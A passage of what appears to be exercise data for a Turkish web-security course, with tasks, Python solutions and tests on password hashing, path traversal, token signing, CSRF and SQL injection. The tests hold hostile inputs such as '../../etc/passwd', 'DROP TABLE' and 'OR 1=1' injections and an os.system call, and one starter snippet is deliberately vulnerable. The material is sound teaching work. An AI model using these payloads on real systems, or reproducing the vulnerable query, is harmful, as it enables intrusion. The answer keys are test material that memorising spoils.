      sol: 'import hashlib, hmac, secrets\n\ndef parola_ozetle(parola, tur=20000):\n    tuz = secrets.token_bytes(16)\n    ozet = hashlib.pbkdf2_hmac("sha256", parola.encode(), tuz, tur)\n    return f"pbkdf2_sha256${tur}${tuz.hex()}${ozet.hex()}"\n\ndef parola_dogrula(parola, kayit):\n    parcalar = kayit.split("$")\n    if len(parcalar) != 4 or parcalar[0] != "pbkdf2_sha256":\n        return False\n    _, tur, tuz_hex, ozet_hex = parcalar\n    aday = hashlib.pbkdf2_hmac("sha256", parola.encode(), bytes.fromhex(tuz_hex), int(tur))\n    return hmac.compare_digest(aday.hex(), ozet_hex)\n',
      tests: 'k1 = parola_ozetle("Anadolu2025!")\nk2 = parola_ozetle("Anadolu2025!")\nassert isinstance(k1, str) and k1.startswith("pbkdf2_sha256$20000$"), f"kayıt biçimi pbkdf2_sha256$20000$... olmalı; gelen {k1}"\np = k1.split("$")\nassert len(p) == 4 and len(bytes.fromhex(p[2])) == 16 and len(bytes.fromhex(p[3])) == 32, "16 bayt tuz ve 32 bayt SHA-256 özeti hex olarak saklanmalı"\nassert k1 != k2, "aynı parola iki kez özetlenince tuz farklı olduğu için kayıtlar farklı olmalı"\nassert parola_dogrula("Anadolu2025!", k1) is True, "doğru parola True"\nassert parola_dogrula("anadolu2025!", k1) is False, "harf duyarlı: yanlış parola False"\nassert parola_dogrula("x", "md5$abc") is False and parola_dogrula("x", "sha1$1$00$00") is False, "bozuk ya da desteklenmeyen kayıt False"\nassert "compare_digest" in __source__, "karşılaştırmada hmac.compare_digest kullanılmalı"\nassert parola_dogrula("1234", parola_ozetle("1234", tur=1000)) is True, "tur parametresi kayda yazılmalı ve doğrulamada kullanılmalı"\n',
      hints: ['Tuz rastgele ve kullanıcıya özgü olmalı: secrets.token_bytes(16).', 'Kayıt, doğrulama için gereken her şeyi (algoritma, tur, tuz) taşımalı ki tur sayısını ileride artırabilesin.', 'aday = hashlib.pbkdf2_hmac("sha256", parola.encode(), bytes.fromhex(tuz_hex), int(tur))'],
      why: 'Django\'nun parola alanı da tam olarak bu biçimi kullanır (algoritma$tur$tuz$özet). Parametreleri kayda yazmak, ileride tur sayısını artırdığında eski kayıtları doğrulamaya devam etmeni sağlar.' },
    { id: 'web-guvenlik-3',
      t: 'code',
      stage: 'Rehberli',
      diff: 2,
      q: '<p><code>guvenli_yol(kok, ad)</code> fonksiyonunu yaz: <code>kok</code> bir <code>Path</code>, <code>ad</code> kullanıcının istediği göreli dosya yoludur. Birleşik yolu <code>resolve()</code> ile çözüp kök klasörün içinde kalıyorsa çözülmüş yolu döndür; dışına çıkıyorsa (<code>..</code>, mutlak yol ya da benzer adlı kardeş klasör) <code>PermissionError</code> fırlat. Boş ad da reddedilsin.</p>',
      guide: ['Kökü de resolve() ile gerçek yola çevir.', 'Ad boşsa hemen PermissionError fırlat.', '(kok / ad).resolve() ile hedef yolu hesapla.', 'hedef.is_relative_to(kok) değilse ya da hedef kökün kendisiyse PermissionError fırlat.', 'Hedefi döndür.'],
      example: 'from pathlib import Path\nk = Path("/tmp/a").resolve()\nprint((k / "b/../c.txt").resolve(), (k / "c.txt").resolve().is_relative_to(k))\n',
      start: 'from pathlib import Path\n\ndef guvenli_yol(kok, ad):\n    kok = Path(kok).resolve()\n    # TODO: boş adı reddet, yolu çöz, kökün içinde mi kontrol et\n    return kok / ad\n',
      sol: 'from pathlib import Path\n\ndef guvenli_yol(kok, ad):\n    kok = Path(kok).resolve()\n    if not ad:\n        raise PermissionError("boş dosya adı")\n    hedef = (kok / ad).resolve()\n    if hedef == kok or not hedef.is_relative_to(kok):\n        raise PermissionError(f"izin verilmeyen yol: {ad}")\n    return hedef\n',
      tests: 'import os, tempfile\nfrom pathlib import Path\ntaban = Path(tempfile.mkdtemp())\nkok = taban / "raporlar"\n(kok / "2025").mkdir(parents=True)\n(taban / "raporlar_gizli").mkdir()\nassert guvenli_yol(kok, "2025/ocak.csv") == (kok / "2025" / "ocak.csv").resolve(), "kök içindeki yol çözülmüş haliyle dönmeli"\nassert guvenli_yol(kok, "2025/../subat.csv") == (kok / "subat.csv").resolve(), "kök içinde kalan .. serbest"\nfor kotu in ["../../etc/passwd", "/etc/passwd", "../raporlar_gizli/maas.csv", "", ".", "2025/../.."]:\n    try:\n        guvenli_yol(kok, kotu)\n        assert False, f"{kotu!r} reddedilmeliydi (PermissionError)"\n    except PermissionError:\n        pass\n',
      hints: ['Path / "/etc/passwd" mutlak yolla birleşince kökü tamamen atar; resolve sonrası kontrol bunu yakalar.', 'Metin startswith yerine Path.is_relative_to kullan: klasör sınırına bakar.', 'if hedef == kok or not hedef.is_relative_to(kok): raise PermissionError(...)'],
      why: 'Önce çöz, sonra kontrol et: resolve() .. ve sembolik bağları gerçek yola indirger; is_relative_to klasör sınırlarını karşılaştırır, böylece "raporlar_gizli" gibi kardeş klasörler ve mutlak yollar da yakalanır.' },
    { id: 'web-guvenlik-4',
      t: 'code',
      stage: 'Rehberli',
      diff: 1,
      q: '<p>KVKK için ekranda ve logda gösterilecek müşteri kaydını maskeleyen <code>maskele_kayit(kayit)</code> fonksiyonunu yaz. Orijinal sözlüğü değiştirmeden yeni sözlük döndürsün:</p><ul><li><code>tc</code>: ilk 3 ve son 2 hane açık, arası <code>*</code> → <code>"123******01"</code></li><li><code>telefon</code>: yalnız son 4 hane açık, öncesi aynı uzunlukta <code>*</code> → <code>"*******4567"</code></li><li><code>eposta</code>: kullanıcı adının ilk harfi + <code>"***"</code> + <code>@</code> + alan adı → <code>"a***@example.com"</code></li><li>Diğer alanlar aynen kalsın; bu üç alandan biri yoksa atlansın.</li></ul>',
      guide: ['dict(kayit) ile kopya al.', 'Her alan için "kopyada var mı?" kontrolü yap.', 'tc: dilimlerle ilk 3 + "*" * (uzunluk - 5) + son 2.', 'telefon: "*" * (uzunluk - 4) + son 4.', 'eposta: split("@") ile ayır, ilk harf + "***@" + alan.'],
      example: 'kart = "4543123412341234"\nprint("*" * (len(kart) - 4) + kart[-4:])\n',
      start: 'def maskele_kayit(kayit):\n    sonuc = dict(kayit)\n    # TODO: tc, telefon, eposta alanlarını maskele\n    return sonuc\n',
      sol: 'def maskele_kayit(kayit):\n    sonuc = dict(kayit)\n    if "tc" in sonuc:\n        tc = sonuc["tc"]\n        sonuc["tc"] = tc[:3] + "*" * (len(tc) - 5) + tc[-2:]\n    if "telefon" in sonuc:\n        t = sonuc["telefon"]\n        sonuc["telefon"] = "*" * (len(t) - 4) + t[-4:]\n    if "eposta" in sonuc:\n        ad, alan = sonuc["eposta"].split("@", 1)\n        sonuc["eposta"] = ad[0] + "***@" + alan\n    return sonuc\n',
      tests: 'k = {"ad": "Ayşe", "tc": "12345678901", "telefon": "05321234567", "eposta": "ayse.kaya@example.com", "il": "İzmir"}\nm = maskele_kayit(k)\nassert m["tc"] == "123******01", f"tc maskesi hatalı: {m[\'tc\']}"\nassert m["telefon"] == "*******4567", f"telefon maskesi hatalı: {m[\'telefon\']}"\nassert m["eposta"] == "a***@example.com", f"e-posta maskesi hatalı: {m[\'eposta\']}"\nassert m["ad"] == "Ayşe" and m["il"] == "İzmir", "diğer alanlar korunmalı"\nassert k["tc"] == "12345678901", "orijinal kayıt değişmemeli"\nassert maskele_kayit({"ad": "Can"}) == {"ad": "Can"}, "maskelenecek alan yoksa kayıt aynen dönmeli"\n',
      hints: ['Kopya üzerinde çalış: sonuc = dict(kayit).', 'Uzunluk korunmalı: "*" * (len(tc) - 5).', 'ad, alan = eposta.split("@", 1)'],
      why: 'Maskeleme, verinin varlığını ve biçimini gösterip kimliği gizler; müşteri hizmetleri ekranında ve loglarda KVKK\'nın veri minimizasyonu ilkesinin pratik karşılığıdır. Orijinali değiştirmemek, asıl kaydın bozulmasını önler.' },
    { id: 'web-guvenlik-5',
      t: 'code',
      stage: 'Kendin yaz',
      diff: 3,
      q: '<p>JWT benzeri imzalı token yaz.</p><ul><li><code>token_uret(yuk, anahtar)</code>: <code>yuk</code> sözlüğünü <code>json.dumps(yuk, sort_keys=True)</code> ile metne çevirip base64url (sondaki <code>=</code> dolgusu atılmış) kodlasın; imza = <code>HMAC-SHA256(anahtar, kodlu_yuk)</code>, o da base64url. Sonuç: <code>"kodlu_yuk.kodlu_imza"</code>.</li><li><code>token_dogrula(token, anahtar, simdi)</code>: biçim bozuksa ya da imza tutmuyorsa <code>ValueError("imza")</code>, yükteki <code>exp</code> değeri <code>simdi</code>\'den küçük ya da eşitse <code>ValueError("süre")</code> fırlatsın; aksi halde yük sözlüğünü döndürsün. İmza karşılaştırması sabit zamanlı olsun.</li></ul>',
      start: 'import base64, hashlib, hmac, json\n\ndef token_uret(yuk, anahtar):\n    pass\n\ndef token_dogrula(token, anahtar, simdi):\n    pass\n',
      sol: 'import base64, hashlib, hmac, json\n\ndef _b64(b):\n    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()\n\ndef _b64_coz(s):\n    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))\n\ndef _imza(veri, anahtar):\n    return _b64(hmac.new(anahtar, veri.encode(), hashlib.sha256).digest())\n\ndef token_uret(yuk, anahtar):\n    kodlu = _b64(json.dumps(yuk, sort_keys=True).encode())\n    return f"{kodlu}.{_imza(kodlu, anahtar)}"\n\ndef token_dogrula(token, anahtar, simdi):\n    parcalar = token.split(".")\n    if len(parcalar) != 2:\n        raise ValueError("imza")\n    kodlu, imza = parcalar\n    if not hmac.compare_digest(_imza(kodlu, anahtar), imza):\n        raise ValueError("imza")\n    yuk = json.loads(_b64_coz(kodlu))\n    if yuk.get("exp", 0) <= simdi:\n        raise ValueError("süre")\n    return yuk\n',
      tests: 'import base64, json\nA = b"cok-gizli-anahtar"\nt = token_uret({"sub": "M-101", "rol": "musteri", "exp": 2000}, A)\nassert isinstance(t, str) and t.count(".") == 1 and "=" not in t, "token \\\'yuk.imza\\\' biçiminde ve dolgusuz olmalı"\nassert token_dogrula(t, A, 1500) == {"sub": "M-101", "rol": "musteri", "exp": 2000}, "geçerli token yükü döndürmeli"\ndef hata(f):\n    try:\n        f(); return None\n    except ValueError as e:\n        return str(e)\nassert hata(lambda: token_dogrula(t, A, 2000)) == "süre", "exp <= simdi ise süre hatası"\nassert hata(lambda: token_dogrula(t, b"baska-anahtar", 1500)) == "imza", "yanlış anahtarla imza tutmamalı"\nyuk, imza = t.split(".")\nsahte = base64.urlsafe_b64encode(json.dumps({"exp": 2000, "rol": "admin", "sub": "M-101"}, sort_keys=True).encode()).rstrip(b"=").decode()\nassert hata(lambda: token_dogrula(sahte + "." + imza, A, 1500)) == "imza", "yükü değiştirilmiş (rol: admin) token reddedilmeli"\nassert hata(lambda: token_dogrula("bozuk", A, 1500)) == "imza", "biçimi bozuk token imza hatası vermeli"\nassert "compare_digest" in __source__, "imza karşılaştırması hmac.compare_digest ile yapılmalı"\n',
      hints: ['base64.urlsafe_b64encode(...).rstrip(b"=").decode() kodlar; çözerken dolguyu "=" * (-len(s) % 4) ile geri ekle.', 'İmzayı her zaman kodlu yük metni üzerinden hesapla; doğrularken yeniden hesaplayıp karşılaştır.', 'Önce imzayı doğrula, sonra yükü çözüp exp\'e bak: imzasız veriye güvenme.'],
      why: 'İmza, yükün anahtar sahibi tarafından üretildiğini ve değiştirilmediğini kanıtlar; yük gizli değildir. Doğrulama sırası önemlidir: önce imza, sonra içerik. sort_keys aynı yükün her zaman aynı metne dönüşmesini sağlar.' },
    { id: 'web-guvenlik-6',
      t: 'code',
      stage: 'Kendin yaz',
      diff: 2,
      q: '<p>Anadolu Market ürün listesi kullanıcının seçtiği alana göre sıralanıyor. Sütun adı parametreyle verilemediği için izin listesi gerekir. <code>urun_listesi(db, sirala="ad", yon="asc", en_az=0)</code> fonksiyonunu yaz:</p><ul><li><code>sirala</code> yalnız <code>"ad"</code>, <code>"fiyat"</code>, <code>"stok"</code> olabilir; <code>yon</code> yalnız <code>"asc"</code> ya da <code>"desc"</code> (büyük/küçük harf duyarsız). Aksi halde <code>ValueError</code>.</li><li><code>en_az</code> fiyat alt sınırıdır ve <code>?</code> parametresiyle gitmeli.</li><li><code>urun(ad, fiyat, stok)</code> tablosundan ad listesini döndür.</li></ul>',
      start: 'import sqlite3\n\ndef urun_listesi(db, sirala="ad", yon="asc", en_az=0):\n    pass\n',
      sol: 'import sqlite3\n\nSIRALANABILIR = {"ad", "fiyat", "stok"}\nYONLER = {"asc": "ASC", "desc": "DESC"}\n\ndef urun_listesi(db, sirala="ad", yon="asc", en_az=0):\n    if sirala not in SIRALANABILIR:\n        raise ValueError(f"sıralanamaz alan: {sirala}")\n    yon_sql = YONLER.get(str(yon).lower())\n    if yon_sql is None:\n        raise ValueError(f"geçersiz yön: {yon}")\n    sql = f"SELECT ad FROM urun WHERE fiyat >= ? ORDER BY {sirala} {yon_sql}"\n    return [r[0] for r in db.execute(sql, (en_az,))]\n',
      tests: 'db = sqlite3.connect(":memory:")\ndb.execute("CREATE TABLE urun (ad TEXT, fiyat REAL, stok INTEGER)")\ndb.executemany("INSERT INTO urun VALUES (?, ?, ?)", [("Çay", 120, 40), ("Bardak", 25, 100), ("Kahve", 350, 5)])\nassert urun_listesi(db) == ["Bardak", "Kahve", "Çay"], "varsayılan: ada göre artan"\nassert urun_listesi(db, "fiyat", "DESC") == ["Kahve", "Çay", "Bardak"], "yön büyük harfle de kabul edilmeli"\nassert urun_listesi(db, "stok", "asc", en_az=100) == ["Kahve", "Çay"], "en_az fiyat filtresi"\nfor s, y in [("fiyat; DROP TABLE urun", "asc"), ("ad", "asc; DELETE FROM urun"), ("sifre", "asc")]:\n    try:\n        urun_listesi(db, s, y)\n        assert False, f"{s!r}/{y!r} reddedilmeli"\n    except ValueError:\n        pass\ntry:\n    urun_listesi(db, en_az="0 OR 1=1")\nexcept Exception:\n    pass\nassert db.execute("SELECT COUNT(*) FROM urun").fetchone()[0] == 3, "tablo sağlam kalmalı"\n',
      hints: ['Değerler ? ile, tanımlayıcılar (sütun adı, ASC/DESC) izin listesiyle korunur.', 'yon için küçük harfe çevirip bir sözlükten SQL karşılığını al; yoksa ValueError.'],
      why: 'Parametre yalnız değerler için çalışır; ORDER BY sütunu ve yönü SQL metnine girmek zorundadır. Bu yüzden onları kullanıcı girdisinden değil, kendi tanımladığın sabit kümeden seçersin.' },
    { id: 'web-guvenlik-7',
      t: 'code',
      stage: 'Kendin yaz',
      diff: 2,
      q: '<p>Analiz ekibine KVKK uyumlu veri hazırla. <code>anonimlestir(kayitlar, anahtar)</code> fonksiyonunu yaz; her kayıt <code>{"ad", "tc", "yas", "il", "tutar"}</code> içerir. Çıktıdaki her kayıt yalnız şu alanları taşısın:</p><ul><li><code>kisi</code>: <code>"K-"</code> + HMAC-SHA256(anahtar, tc) hex özetinin ilk 12 karakteri (takma ad: aynı kişi aynı değeri alır)</li><li><code>yas_grubu</code>: <code>"18-29"</code>, <code>"30-44"</code>, <code>"45-64"</code>, <code>"65+"</code> (18 altı <code>"0-17"</code>)</li><li><code>il</code> ve <code>tutar</code> aynen</li></ul><p><code>ad</code> ve <code>tc</code> çıktıda hiçbir biçimde yer almasın.</p>',
      start: 'import hmac, hashlib\n\ndef anonimlestir(kayitlar, anahtar):\n    pass\n',
      sol: 'import hmac, hashlib\n\ndef _yas_grubu(yas):\n    if yas < 18:\n        return "0-17"\n    if yas < 30:\n        return "18-29"\n    if yas < 45:\n        return "30-44"\n    if yas < 65:\n        return "45-64"\n    return "65+"\n\ndef anonimlestir(kayitlar, anahtar):\n    sonuc = []\n    for k in kayitlar:\n        kisi = "K-" + hmac.new(anahtar, k["tc"].encode(), hashlib.sha256).hexdigest()[:12]\n        sonuc.append({"kisi": kisi, "yas_grubu": _yas_grubu(k["yas"]), "il": k["il"], "tutar": k["tutar"]})\n    return sonuc\n',
      tests: 'import hmac, hashlib\nA = b"analiz-anahtari"\nveri = [\n    {"ad": "Ayşe Kaya", "tc": "12345678901", "yas": 34, "il": "İzmir", "tutar": 1500},\n    {"ad": "Can Demir", "tc": "10987654321", "yas": 67, "il": "Ankara", "tutar": 300},\n    {"ad": "Ayşe Kaya", "tc": "12345678901", "yas": 34, "il": "İzmir", "tutar": 250},\n    {"ad": "Ece Ak", "tc": "11111111110", "yas": 29, "il": "Bursa", "tutar": 90},\n]\ns = anonimlestir(veri, A)\nassert len(s) == 4 and set(s[0]) == {"kisi", "yas_grubu", "il", "tutar"}, f"yalnız kisi, yas_grubu, il, tutar alanları olmalı; gelen {set(s[0])}"\nbeklenen = "K-" + hmac.new(A, b"12345678901", hashlib.sha256).hexdigest()[:12]\nassert s[0]["kisi"] == beklenen, "takma ad HMAC-SHA256 hex özetinin ilk 12 karakteri olmalı"\nassert s[0]["kisi"] == s[2]["kisi"] and s[0]["kisi"] != s[1]["kisi"], "aynı kişi aynı, farklı kişi farklı takma ad almalı"\nassert [r["yas_grubu"] for r in s] == ["30-44", "65+", "30-44", "18-29"], "yaş grupları hatalı"\nassert "12345678901" not in str(s) and "Ayşe" not in str(s), "tc ve ad çıktıda hiçbir biçimde yer almamalı"\nassert anonimlestir(veri, b"baska")[0]["kisi"] != beklenen, "anahtar değişince takma ad değişmeli (anahtarsız geri dönüş yok)"\n_g = lambda y: anonimlestir([{"ad": "A", "tc": "1", "yas": y, "il": "Van", "tutar": 1}], A)[0]["yas_grubu"]\nassert [_g(y) for y in (18, 30, 45, 65)] == ["18-29", "30-44", "45-64", "65+"], "Sınır: 18, 30, 45 ve 65 bir üst grubun ilk yaşıdır"\n',
      hints: ['hmac.new(anahtar, tc.encode(), hashlib.sha256).hexdigest()[:12]', 'Yaş grubu için sıralı if zinciri: &lt; 18, &lt; 30, &lt; 45, &lt; 65, aksi 65+.'],
      why: 'Anahtarlı özet (HMAC) düz SHA-256\'dan farklı olarak sözlük saldırısına dayanır: 11 haneli TC uzayı küçüktür ve anahtarsız özet kolayca tersine çevrilebilir. Yaşı aralığa çevirmek (genelleme) yeniden tanımlama riskini azaltır.' },
    { id: 'web-guvenlik-8',
      t: 'code',
      stage: 'Kendin yaz',
      diff: 2,
      q: '<p>Oturuma bağlı CSRF token üret ve doğrula.</p><ul><li><code>csrf_uret(oturum_id, anahtar, zaman)</code>: <code>f"{zaman}.{imza}"</code> döndürsün; imza = <code>HMAC-SHA256(anahtar, f"{oturum_id}|{zaman}")</code> hex özeti.</li><li><code>csrf_dogrula(token, oturum_id, anahtar, simdi, omur=3600)</code>: imza bu oturum için tutuyorsa ve token <code>omur</code> saniyeden eski değilse (ve gelecekten değilse) <code>True</code>, aksi halde <code>False</code> döndürsün. Bozuk biçimde hata fırlatma, <code>False</code> dön. Sabit zamanlı karşılaştır.</li></ul>',
      start: 'import hmac, hashlib\n\ndef csrf_uret(oturum_id, anahtar, zaman):\n    pass\n\ndef csrf_dogrula(token, oturum_id, anahtar, simdi, omur=3600):\n    pass\n',
      sol: 'import hmac, hashlib\n\ndef _imza(oturum_id, anahtar, zaman):\n    return hmac.new(anahtar, f"{oturum_id}|{zaman}".encode(), hashlib.sha256).hexdigest()\n\ndef csrf_uret(oturum_id, anahtar, zaman):\n    return f"{zaman}.{_imza(oturum_id, anahtar, zaman)}"\n\ndef csrf_dogrula(token, oturum_id, anahtar, simdi, omur=3600):\n    try:\n        zaman_s, imza = token.split(".")\n        zaman = int(zaman_s)\n    except (ValueError, AttributeError):\n        return False\n    if not hmac.compare_digest(_imza(oturum_id, anahtar, zaman), imza):\n        return False\n    return 0 <= simdi - zaman <= omur\n',
      tests: 'A = b"csrf-anahtari"\nt = csrf_uret("oturum-abc", A, 1000)\nassert t.startswith("1000.") and len(t) == 5 + 64, "token \\\'zaman.hex_imza\\\' biçiminde olmalı"\nassert csrf_dogrula(t, "oturum-abc", A, 1500) is True, "aynı oturum, süre içinde: True"\nassert csrf_dogrula(t, "oturum-xyz", A, 1500) is False, "başka oturumun token\\\'ı kabul edilmemeli"\nassert csrf_dogrula(t, "oturum-abc", A, 1000 + 3601) is False, "ömrü dolan token reddedilmeli"\nassert csrf_dogrula(t, "oturum-abc", A, 900) is False, "gelecekten gelen token reddedilmeli"\nassert csrf_dogrula("2000." + t.split(".")[1], "oturum-abc", A, 2100) is False, "zamanı değiştirilmiş token reddedilmeli"\nassert csrf_dogrula("bozuk", "oturum-abc", A, 1500) is False and csrf_dogrula(None, "oturum-abc", A, 1500) is False, "bozuk girdi False dönmeli, hata fırlatmamalı"\nassert "compare_digest" in __source__, "hmac.compare_digest kullan"\nassert csrf_dogrula(t, "oturum-abc", A, 4600) is True and csrf_dogrula(t, "oturum-abc", A, 1000) is True, "Sınır: tam omur saniyelik ve aynı anda üretilmiş token geçerli"\n',
      hints: ['İmzaya hem oturum kimliğini hem zamanı kat; böylece ikisi de değiştirilemez.', 'split ve int dönüşümünü try içine al; None.split AttributeError verir.', 'Süre kontrolü: 0 &lt;= simdi - zaman &lt;= omur'],
      why: 'Token oturuma bağlandığı için başka bir kullanıcının token\'ı işe yaramaz; zaman damgası imzanın içinde olduğundan saldırgan süreyi uzatamaz. Django\'nun CSRF ve parola sıfırlama token\'ları da benzer HMAC tabanlı tasarım kullanır.' },
    { id: 'web-guvenlik-9',
      t: 'code',
      stage: 'Hata avı',
      kind: 'bug',
      diff: 2,
      q: '<p>Hatayı bul ve düzelt. Ilgaz Bank\'ın <code>giris(db, kullanici, parola_ozeti)</code> fonksiyonu kullanıcı adı ve parola özeti eşleşirse kullanıcının <code>id</code>\'sini, eşleşmezse <code>None</code> döndürmeli. Sızma testinde kullanıcı adı alanına <code>admin\' --</code> yazılarak parolasız giriş yapıldı. Sorguyu güvenli hale getir.</p>',
      start: 'import sqlite3\n\ndef giris(db, kullanici, parola_ozeti):\n    sql = f"SELECT id FROM kullanici WHERE ad = \'{kullanici}\' AND ozet = \'{parola_ozeti}\'"\n    satir = db.execute(sql).fetchone()\n    return satir[0] if satir else None\n',
      sol: 'import sqlite3\n\ndef giris(db, kullanici, parola_ozeti):\n    sql = "SELECT id FROM kullanici WHERE ad = ? AND ozet = ?"\n    satir = db.execute(sql, (kullanici, parola_ozeti)).fetchone()\n    return satir[0] if satir else None\n',
      tests: 'db = sqlite3.connect(":memory:")\ndb.execute("CREATE TABLE kullanici (id INTEGER, ad TEXT, ozet TEXT)")\ndb.executemany("INSERT INTO kullanici VALUES (?, ?, ?)", [(1, "admin", "a1b2"), (2, "o\\\'neil", "c3d4")])\nassert giris(db, "admin", "a1b2") == 1, "doğru bilgilerle giriş çalışmalı"\nassert giris(db, "admin", "yanlis") is None, "yanlış özet None"\nassert giris(db, "admin\\\' --", "herhangi") is None, "yorum satırı enjeksiyonu (admin\\\' --) engellenmeli"\nassert giris(db, "x\\\' OR \\\'1\\\'=\\\'1\\\' --", "") is None, "OR 1=1 enjeksiyonu engellenmeli"\nassert giris(db, "o\\\'neil", "c3d4") == 2, "adında kesme işareti olan meşru kullanıcı da giriş yapabilmeli"\n',
      hints: ['f-string ile SQL kurmak, kullanıcının tırnak kapatıp kendi SQL\'ini yazmasına izin verir.', 'Yer tutucu kullan: "... WHERE ad = ? AND ozet = ?" ve değerleri ikinci argümanda demet olarak ver.'],
      why: '"admin\' --" girdisi tırnağı kapatır ve -- ile sorgunun geri kalanını (parola kontrolü) yoruma çevirir. Parametreli sorguda tüm girdi tek bir değerdir; ayrıca o\'neil gibi meşru adlar da sorunsuz çalışır.' },
    { id: 'web-guvenlik-10',
      t: 'code',
      stage: 'Hata avı',
      kind: 'bug',
      diff: 2,
      q: '<p>Hatayı bul ve düzelt. Bir stajyerin yazdığı parola saklama kodu testlerden geçiyor ama güvenlik incelemesinde üç sorun bulundu: tuz tüm kullanıcılar için aynı, özet tek tur SHA-256 (çok hızlı), karşılaştırma <code>==</code> ile yapılıyor. <code>kayit_olustur(parola)</code> ve <code>dogrula(parola, kayit)</code> fonksiyonlarının <b>arayüzünü koruyarak</b> düzelt: kayıt <code>{"tuz": hex, "ozet": hex, "tur": int}</code> sözlüğü olsun; her kayıtta <code>secrets</code> ile 16 baytlık farklı tuz, en az 10000 turluk <code>pbkdf2_hmac</code> ve <code>hmac.compare_digest</code> kullan.</p>',
      start: 'import hashlib\n\nTUZ = "ilgaz_bank"\n\ndef kayit_olustur(parola):\n    ozet = hashlib.sha256((TUZ + parola).encode()).hexdigest()\n    return {"tuz": TUZ.encode().hex(), "ozet": ozet, "tur": 1}\n\ndef dogrula(parola, kayit):\n    tuz = bytes.fromhex(kayit["tuz"]).decode()\n    return hashlib.sha256((tuz + parola).encode()).hexdigest() == kayit["ozet"]\n',
      sol: 'import hashlib, hmac, secrets\n\nTUR = 10000\n\ndef kayit_olustur(parola):\n    tuz = secrets.token_bytes(16)\n    ozet = hashlib.pbkdf2_hmac("sha256", parola.encode(), tuz, TUR)\n    return {"tuz": tuz.hex(), "ozet": ozet.hex(), "tur": TUR}\n\ndef dogrula(parola, kayit):\n    tuz = bytes.fromhex(kayit["tuz"])\n    aday = hashlib.pbkdf2_hmac("sha256", parola.encode(), tuz, kayit["tur"])\n    return hmac.compare_digest(aday.hex(), kayit["ozet"])\n',
      tests: 'a = kayit_olustur("Gizli!2025")\nb = kayit_olustur("Gizli!2025")\nassert dogrula("Gizli!2025", a) is True and dogrula("gizli!2025", a) is False, "doğrulama doğru çalışmalı"\nassert a["tuz"] != b["tuz"], "her kayıt kendi rastgele tuzunu almalı"\nassert a["ozet"] != b["ozet"], "aynı parola farklı kullanıcılarda farklı özet üretmeli"\nassert len(bytes.fromhex(a["tuz"])) >= 16, "tuz en az 16 bayt olmalı"\nassert a["tur"] >= 10000, "en az 10000 tur PBKDF2 kullanılmalı"\nassert "pbkdf2_hmac" in __source__ and "compare_digest" in __source__ and "secrets" in __source__, "pbkdf2_hmac, secrets ve hmac.compare_digest kullanılmalı"\n',
      hints: ['Sabit tuz, aynı parolalı kullanıcıları ele verir ve tek bir önceden hesaplanmış tabloyla hepsine saldırılabilir.', 'secrets.token_bytes(16) + hashlib.pbkdf2_hmac("sha256", parola.encode(), tuz, TUR); doğrulamada kayit["tur"] kullan.'],
      why: 'Üç katmanlı düzeltme: kullanıcıya özgü rastgele tuz (tablo saldırılarına karşı), yavaş yinelemeli özet (kaba kuvvete karşı), sabit zamanlı karşılaştırma (zamanlama sızıntısına karşı). Kodun testleri geçmesi güvenli olduğu anlamına gelmez; güvenlik gereksinimleri de test edilmelidir.' },
    { id: 'web-guvenlik-11',
      t: 'code',
      stage: 'Meydan okuma',
      diff: 3,
      q: '<p>Kullanıcıların kampanya formülü girebildiği bir ekran için <code>eval</code> yerine güvenli bir değerlendirici yaz: <code>guvenli_hesapla(ifade, degiskenler)</code>. <code>ast.parse(ifade, mode="eval")</code> ile ağacı al ve yalnız şunlara izin ver: sayı sabitleri (int/float), <code>degiskenler</code> sözlüğündeki adlar, ikili işlemler <code>+ - * / %</code>, tekli eksi, parantez. Başka her şeyde (fonksiyon çağrısı, öznitelik erişimi, bilinmeyen ad, metin sabiti, <code>**</code>, karşılaştırma) <code>ValueError</code> fırlat. Sözdizimi hatası da <code>ValueError</code> olsun.</p><p>Örnek: <code>guvenli_hesapla("tutar * (1 - oran) + kargo", {"tutar": 200, "oran": 0.1, "kargo": 30})</code> → <code>210.0</code></p>',
      start: 'import ast\n\ndef guvenli_hesapla(ifade, degiskenler):\n    pass\n',
      sol: 'import ast, operator\n\nIKILI = {ast.Add: operator.add, ast.Sub: operator.sub, ast.Mult: operator.mul,\n         ast.Div: operator.truediv, ast.Mod: operator.mod}\n\ndef guvenli_hesapla(ifade, degiskenler):\n    try:\n        agac = ast.parse(ifade, mode="eval")\n    except SyntaxError as e:\n        raise ValueError(f"sözdizimi hatası: {e}") from None\n\n    def hesapla(d):\n        if isinstance(d, ast.Expression):\n            return hesapla(d.body)\n        if isinstance(d, ast.Constant) and type(d.value) in (int, float):\n            return d.value\n        if isinstance(d, ast.Name):\n            if d.id not in degiskenler:\n                raise ValueError(f"bilinmeyen ad: {d.id}")\n            return degiskenler[d.id]\n        if isinstance(d, ast.BinOp) and type(d.op) in IKILI:\n            return IKILI[type(d.op)](hesapla(d.left), hesapla(d.right))\n        if isinstance(d, ast.UnaryOp) and isinstance(d.op, ast.USub):\n            return -hesapla(d.operand)\n        raise ValueError(f"izin verilmeyen ifade: {type(d).__name__}")\n\n    return hesapla(agac)\n',
      tests: 'v = {"tutar": 200, "oran": 0.1, "kargo": 30}\nassert abs(guvenli_hesapla("tutar * (1 - oran) + kargo", v) - 210.0) < 1e-9, "örnek formül 210.0 vermeli"\nassert guvenli_hesapla("-tutar % 7 + 2", v) == (-200 % 7) + 2, "tekli eksi ve mod desteklenmeli"\nassert guvenli_hesapla("3", {}) == 3, "tek sabit"\nkotuler = ["__import__(\\\'os\\\').system(\\\'ls\\\')", "tutar.__class__", "open(\\\'x\\\')", "2 ** 1000000", "tutar > 5", "\\\'a\\\' * 3", "bilinmeyen + 1", "tutar +", "[1, 2]", "True + 1"]\nfor k in kotuler:\n    try:\n        guvenli_hesapla(k, v)\n        assert False, f"{k!r} reddedilmeliydi"\n    except ValueError:\n        pass\n    except Exception as e:\n        assert False, f"{k!r} için ValueError beklenirken {type(e).__name__} geldi"\n',
      hints: ['Özyinelemeli bir hesapla(dugum) yaz; her düğüm türünü açıkça ele al, gerisini reddet (izin listesi).', 'ast.Constant\'ta type(d.value) in (int, float) kontrolü True/False ve metinleri dışarıda bırakır (bool, int\'in alt sınıfıdır).', 'İşlemler için {ast.Add: operator.add, ...} eşlemesi; ** (ast.Pow) bilerek listede yok: devasa sayılarla hizmet dışı bırakmaya yol açar.'],
